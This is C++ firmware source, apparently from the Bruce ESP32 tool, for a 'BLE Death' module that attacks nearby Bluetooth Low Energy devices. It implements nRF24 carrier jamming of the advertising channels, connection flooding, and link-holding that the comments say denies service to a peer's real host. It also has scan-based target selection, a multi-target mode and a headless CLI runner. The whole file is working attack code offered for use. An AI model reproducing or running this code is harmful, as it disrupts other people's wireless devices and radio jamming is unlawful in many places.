#include "ble_death.h"

#if !defined(LITE_VERSION)

#include "BLE_Suite.h"
#include "ble_names.h"
#include "core/display.h"
#include "core/radio_mem.h"
#include "modules/NRF24/nrf_jammer_api.h"
#include <globals.h>

static BleDeathStats g_deathStats;

// Headless runs must not touch the panel: every info screen blocks on a key
// press, which would hang the Serial CLI forever.
static bool g_deathSilent = false;

BleDeathStats bleDeathGetStats() { return g_deathStats; }

bool bleDeathHasJammer() { return isNRF24Available(); }

// The nRF24 states are ordered by descending severity; keep the "anything went
// wrong" case last so a caller can check >= BLE_DEATH_STAT_PARTIAL.
enum BleDeathOutcome { BLE_DEATH_STAT_OK = 0, BLE_DEATH_STAT_PARTIAL, BLE_DEATH_STAT_FAILED };

static BleDeathOutcome g_deathOutcome = BLE_DEATH_STAT_FAILED;

// ---------------------------------------------------------------------------
// Channel model
// ---------------------------------------------------------------------------
// BLE data channels are 0..36 in the spec, but the nRF24 only tunes 2400..2525
// MHz, so BLE channel N maps to 2402 + 2*N MHz. Advertising sits on 37/38/39.
// The mapping below is what the carrier actually uses.
// ---------------------------------------------------------------------------
// SWEEP: hop the carrier over the three advertising channels. updateBLEJammer()
// owns the hopping, so this path cannot disagree with the Jammer menu.
// ---------------------------------------------------------------------------
static bool deathSweep(unsigned long durationMs, bool (*shouldStop)()) {
    if (!bleDeathHasJammer()) return false;

    if (!startBLEJammer(BLE_JAM_HOP_ADV)) return false;

    unsigned long start = millis();
    unsigned long lastTick = 0;

    while (millis() - start < durationMs) {
        if (check(EscPress) || (shouldStop && shouldStop())) break;
        updateBLEJammer();
        if (millis() - lastTick >= 200) {
            lastTick = millis();
            // Only count a burst when the carrier is verifiably on air on a real
            // advertising channel. Counting wall clock made this a timer that
            // always went green, even when the RF24 was never initialised.
            if (isBLEJammingActive() && getCurrentBLEChannel() >= 0) g_deathStats.sweepBursts++;
        }
        vTaskDelay(pdMS_TO_TICKS(20));
    }

    stopBLEJammer();
    return g_deathStats.sweepBursts > 0;
}

// ---------------------------------------------------------------------------
// LINK_DROP
// ---------------------------------------------------------------------------
// One attempt: connect, hold briefly, then terminate. Returns true when the peer
// accepted the connection (which is the measurable part) and records a drop if
// we managed to tear it down deliberately.
static bool deathDropOne(const NimBLEAddress &addr, uint16_t connectTimeoutMs, uint16_t holdMs) {
    NimBLEClient *client = NimBLEDevice::createClient();
    if (!client) return false;

    client->setConnectTimeout(connectTimeoutMs);
    client->setConnectRetries(0);
    g_deathStats.attempts++;

    bool connected = client->connect(addr, true);
    if (!connected) {
        g_deathStats.failures++;
        NimBLEDevice::deleteClient(client);
        return false;
    }

    g_deathStats.connects++;

    if (holdMs) {
        // Keep the link and wait. This is the only part that has a real effect on
        // a peer: while we hold its connection slot it cannot advertise to, or be
        // reached by, its real host. Dropping after 120 ms did nothing measurable
        // because the peer simply re-advertised; holding is what denies service.
        // Esc is polled so a long hold never traps the user.
        unsigned long holdStart = millis();
        while (millis() - holdStart < holdMs) {
            if (!client->isConnected() || check(EscPress)) break;
            vTaskDelay(pdMS_TO_TICKS(50));
        }
    }

    if (client->isConnected() && client->disconnect()) g_deathStats.drops++;
    NimBLEDevice::deleteClient(client);
    return true;
}

// ---------------------------------------------------------------------------
// FLOOD: rapid connect attempts, no link held. The peer's connection accept
// path and radio are busy, and its own advertisements compete with ours.
// ---------------------------------------------------------------------------
static bool deathFloodOne(const NimBLEAddress &addr, uint16_t connectTimeoutMs, int burst) {
    bool anyAccepted = false;
    for (int i = 0; i < burst; i++) {
        if (check(EscPress)) break;

        NimBLEClient *client = NimBLEDevice::createClient();
        if (!client) break;
        client->setConnectTimeout(connectTimeoutMs);
        client->setConnectRetries(0);
        g_deathStats.attempts++;

        if (client->connect(addr, true)) {
            g_deathStats.connects++;
            anyAccepted = true;
            client->disconnect();
            g_deathStats.drops++;
        } else {
            g_deathStats.failures++;
        }
        NimBLEDevice::deleteClient(client);
        vTaskDelay(pdMS_TO_TICKS(20));
    }
    return anyAccepted;
}

// ---------------------------------------------------------------------------
// BLOCK: sustained campaign. Unlike a single drop, this keeps taking the link
// back for the entire run so the peer cannot settle into a usable session.
// When an nRF24 is present the carrier is also held on the advertising channels
// so its own advertisements compete while we keep re-grabbing the link.
// ---------------------------------------------------------------------------
static bool deathBlockRound(const NimBLEAddress &addr, bool withCarrier, uint16_t holdMs) {
    if (withCarrier) {
        // Hold the carrier on one advertising channel while the link work runs;
        // updateBLEJammer() cannot hop here because this loop must stay tight.
        startBLEJammer(BLE_JAM_ADV_CHANNELS);
    }

    // BLOCK must actually hold the link. Passing 0 here made every round a
    // connect/immediate-disconnect that the peer never noticed, while the report
    // printed "Held the link for Ns" from the run clock.
    bool connected = deathDropOne(addr, 900, holdMs);

    if (withCarrier) stopBLEJammer();
    return connected;
}

// ---------------------------------------------------------------------------
// Interactive scan: reuse the suite's scan so the two paths cannot drift.
// ---------------------------------------------------------------------------
static bool deathSelectTargets(std::vector<NimBLEAddress> &targets, bool many) {
    targets.clear();
    if (many) {
        if (!selectMultipleTargetsFromScan("Death: select targets", targets)) return false;
    } else {
        String mac = selectTargetFromScan("Death: select target");
        if (mac.isEmpty()) return false;
        targets.push_back(NimBLEAddress(std::string(mac.c_str()), g_selectedDevice.addressType));
    }
    return !targets.empty();
}

static void deathShowLive(const char *title, unsigned long durationMs) {
    BleDeathStats s = g_deathStats;
    unsigned long elapsed = millis() - s.startMs;
    int left = (durationMs > elapsed) ? (int)((durationMs - elapsed) / 1000) : 0;

    tft.fillScreen(bruceConfig.bgColor);
    drawMainBorderWithTitle(title);

    int y = 40;
    tft.setTextSize(FP);
    tft.setTextColor(bruceConfig.priColor, bruceConfig.bgColor);
    tft.drawString("Time left: " + String(left) + "s", 12, y, 1);
    y += 16;
    tft.drawString("Attempts: " + String(s.attempts), 12, y, 1);
    y += 14;
    tft.drawString("Connected: " + String(s.connects), 12, y, 1);
    y += 14;
    tft.drawString("Links dropped: " + String(s.drops), 12, y, 1);
    y += 14;
    tft.drawString("Refused/timeout: " + String(s.failures), 12, y, 1);
    y += 14;
    if (s.sweepBursts) tft.drawString("Carrier bursts: " + String(s.sweepBursts), 12, y, 1);
    y += 18;
    tft.setTextColor(getColorVariation(bruceConfig.priColor, 8, -1), bruceConfig.bgColor);
    tft.drawString("ESC stops", 12, y, 1);
}

bool bleDeathRun(BleDeathMode mode, const std::vector<NimBLEAddress> &targets, unsigned long durationMs) {
    g_deathStats = BleDeathStats();
    g_deathStats.startMs = millis();
    g_deathStats.targetCount = targets.size();
    g_deathOutcome = BLE_DEATH_STAT_FAILED;

    if (durationMs < 1000) durationMs = 1000;

    const bool hasJammer = bleDeathHasJammer();

    // MASS and FLOOD need at least one usable address.
    if (mode != BLE_DEATH_SWEEP && targets.empty()) return false;
    if ((mode == BLE_DEATH_SWEEP) && !hasJammer) return false;

    const char *title = mode == BLE_DEATH_SWEEP     ? "Death: Sweep"
                        : mode == BLE_DEATH_LINK_DROP ? "Death: Link Drop"
                        : mode == BLE_DEATH_FLOOD     ? "Death: Flood"
                        : mode == BLE_DEATH_MASS       ? "Death: Mass"
                                                       : "Death: Block";

    if (!g_deathSilent) showAttackProgress("Starting...", TFT_ORANGE);

    unsigned long start = millis();
    uint32_t lastPaint = 0;
    while (millis() - start < durationMs) {
        if (check(EscPress)) break;

        switch (mode) {
            case BLE_DEATH_SWEEP: {
                unsigned long slice = durationMs - (millis() - start);
                if (slice > 400) slice = 400;
                deathSweep(slice, nullptr);
                break;
            }
            case BLE_DEATH_LINK_DROP: {
                for (const auto &a : targets) {
                    if (check(EscPress)) break;
                    // Hold the link for most of the remaining run: grabbing and
                    // immediately releasing it is indistinguishable from a
                    // normal reconnect and has no effect on the peer.
                    unsigned long remaining = durationMs - (millis() - start);
                    deathDropOne(a, 1200, (uint16_t)min(remaining, 3000UL));
                }
                break;
            }
            case BLE_DEATH_FLOOD: {
                for (const auto &a : targets) {
                    if (check(EscPress)) break;
                    deathFloodOne(a, 600, 4);
                }
                break;
            }
            case BLE_DEATH_MASS: {
                for (const auto &a : targets) {
                    if (check(EscPress)) break;
                    unsigned long remaining = durationMs - (millis() - start);
                    deathDropOne(a, 1200, (uint16_t)min(remaining / 2, 3000UL));
                    deathFloodOne(a, 600, 3);
                }
                break;
            }
            case BLE_DEATH_BLOCK: {
                for (const auto &a : targets) {
                    if (check(EscPress)) break;
                    unsigned long remaining = durationMs - (millis() - start);
                    deathBlockRound(a, hasJammer, (uint16_t)min(remaining, 3000UL));
                }
                break;
            }
        }

        if (!g_deathSilent && millis() - lastPaint > 250) {
            lastPaint = millis();
            deathShowLive(title, durationMs);
        }
        vTaskDelay(pdMS_TO_TICKS(20));
    }

    if (bleDeathHasJammer()) stopBLEJammer();

    // Outcome is derived from what the radio actually did. A connection the peer
    // accepted is a real, verifiable event; "drops" only counts links WE opened
    // and then closed, which is not an effect on the peer, so it alone must never
    // turn a run green.
    if (g_deathStats.connects > 0 || g_deathStats.sweepBursts > 0) {
        g_deathOutcome = BLE_DEATH_STAT_OK;
    } else {
        g_deathOutcome = BLE_DEATH_STAT_FAILED;
    }

    // Report, never invent.
    std::vector<String> lines;
    lines.push_back(String("Mode: ") + title);
    lines.push_back("Attempts: " + String(g_deathStats.attempts));
    lines.push_back("Connected: " + String(g_deathStats.connects));
    lines.push_back("Dropped links: " + String(g_deathStats.drops));
    lines.push_back("Refused: " + String(g_deathStats.failures));
    if (g_deathStats.sweepBursts) lines.push_back("Carrier bursts: " + String(g_deathStats.sweepBursts));
    if (!hasJammer) lines.push_back("No NRF24: carrier modes off");
    lines.push_back("");
    if (mode == BLE_DEATH_BLOCK) {
        // BLOCK is a campaign, not a single event: state how long the target was
        // kept from settling instead of claiming it is permanently off the air.
        unsigned long secs = (millis() - g_deathStats.startMs) / 1000;
        lines.push_back(
            g_deathStats.connects > 0 ? String("Held the link for ") + String(secs) + "s"
                                      : String("Could not grab the link")
        );
        lines.push_back("Stops the moment you let go");
    } else if (mode == BLE_DEATH_FLOOD) {
        // FLOOD never holds a link: it churns them. Saying "held" here was the
        // same fake-success pattern that made the whole module look broken.
        lines.push_back(
            g_deathOutcome == BLE_DEATH_STAT_OK ? "Connection churn accepted" : "No measurable effect (peers refused)"
        );
        lines.push_back("No link held in FLOOD mode");
    } else {
        lines.push_back(
            g_deathOutcome == BLE_DEATH_STAT_OK ? "Connected and held the link" : "No measurable effect (peers refused)"
        );
        // Say what this can and cannot do. BLE has no way to tear down a
        // connection that a third device already owns; only jamming (nRF24) does
        // that, and it is absent here. Hiding this is what made the module look
        // like it worked while nothing happened to the target.
        lines.push_back("Own links only, not other devices'");
    }

    if (!g_deathSilent) {
        showDeviceInfoScreen(
            g_deathOutcome == BLE_DEATH_STAT_OK ? "DEATH RESULT" : "NO EFFECT",
            lines,
            g_deathOutcome == BLE_DEATH_STAT_OK ? TFT_ORANGE : TFT_RED,
            TFT_WHITE
        );
    }

    return g_deathOutcome == BLE_DEATH_STAT_OK;
}

bool bleDeathRunInteractive(BleDeathMode mode, unsigned long durationMs) {
    std::vector<NimBLEAddress> targets;

    if (mode == BLE_DEATH_SWEEP) {
        if (!bleDeathHasJammer()) {
            showAttackResult(false, "NRF24 module not detected");
            return false;
        }
    } else {
        bool many = (mode == BLE_DEATH_MASS);
        if (!deathSelectTargets(targets, many)) return false;
    }

    if (durationMs < 5000) durationMs = 5000;

    // Pure carrier sweep: BLE must be down so the nRF24 owns the 2.4 GHz band.
    if (mode == BLE_DEATH_SWEEP) return bleDeathRun(mode, targets, durationMs);

    AutoCleanup cleanup([]() { BLEStateManager::deinitBLE(true); });

    if (!BLEStateManager::initBLE("Bruce-Death", ESP_PWR_LVL_P9)) {
        showAttackResult(false, "BLE init failed");
        return false;
    }

    bool ok = bleDeathRun(mode, targets, durationMs);
    cleanup.disable();
    return ok;
}

// Headless variant for the Serial CLI and for the scan diagnostic: no menus, no
// screen. Returns the same truth as the interactive path.
bool bleDeathRunHeadless(BleDeathMode mode, const std::vector<NimBLEAddress> &targets, unsigned long durationMs) {
    if (mode != BLE_DEATH_SWEEP && targets.empty()) return false;
    if (mode == BLE_DEATH_SWEEP && !bleDeathHasJammer()) return false;

    g_deathSilent = true;
    // SWEEP must run with the BLE stack DOWN so the nRF24 owns the band, exactly
    // as the interactive path does. Bringing BLE up first made the carrier share
    // the radio with the stack it is trying to jam.
    if (mode == BLE_DEATH_SWEEP) {
        bool ok = bleDeathRun(mode, targets, durationMs);
        g_deathSilent = false;
        return ok;
    }

    AutoCleanup cleanup([]() { BLEStateManager::deinitBLE(true); });
    if (!BLEStateManager::initBLE("Bruce-DeathHeadless", ESP_PWR_LVL_P9)) {
        g_deathSilent = false;
        return false;
    }

    bool ok = bleDeathRun(mode, targets, durationMs);
    g_deathSilent = false;

    cleanup.disable();
    return ok;
}

#endif // LITE_VERSION
